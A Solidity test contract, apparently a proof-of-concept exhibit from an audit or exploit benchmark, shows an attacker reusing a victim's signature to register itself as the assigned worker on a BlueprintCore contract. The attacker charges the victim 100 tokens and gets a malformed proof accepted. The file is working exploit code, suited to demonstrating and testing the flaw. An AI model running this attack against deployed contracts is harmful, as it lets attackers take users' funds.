// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../src/BlueprintCore.sol";

contract Exploit_447_L04_r2 is ExhibitHarness {
    function exploit() internal override {
        address victim = vm.addr(0xA11CE);
        address attacker = address(0xB0B);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        // Setup payment token and cost
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        bytes32 pid = keccak256("proj");
        string memory proposal = "proposal";
        string memory url = "app.crestal.network";
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        // Attacker uses victim's signature, sets self as private worker, charges victim
        vm.prank(attacker);
        bytes32 requestID = blueprint.createAgentWithTokenWithSig(
            pid, proposal, attacker, url, address(mockToken), sig
        );

        // Attacker submits malformed proof as the assigned worker
        vm.prank(attacker);
        blueprint.submitProofOfDeployment(pid, requestID, "malformed-proof");

        // Assertions
        (BlueprintCore.Status status, address worker) = blueprint.requestDeploymentStatus(requestID);
        assertEq(uint256(status), uint256(BlueprintCore.Status.GeneratedProof), "proof not accepted");
        assertEq(worker, attacker, "worker mismatch");
        assertEq(mockToken.balanceOf(victim), 900e18, "victim did not pay");
        assertEq(mockToken.balanceOf(blueprint.feeCollectionWalletAddress()), 100e18, "fee not collected");
    }
}
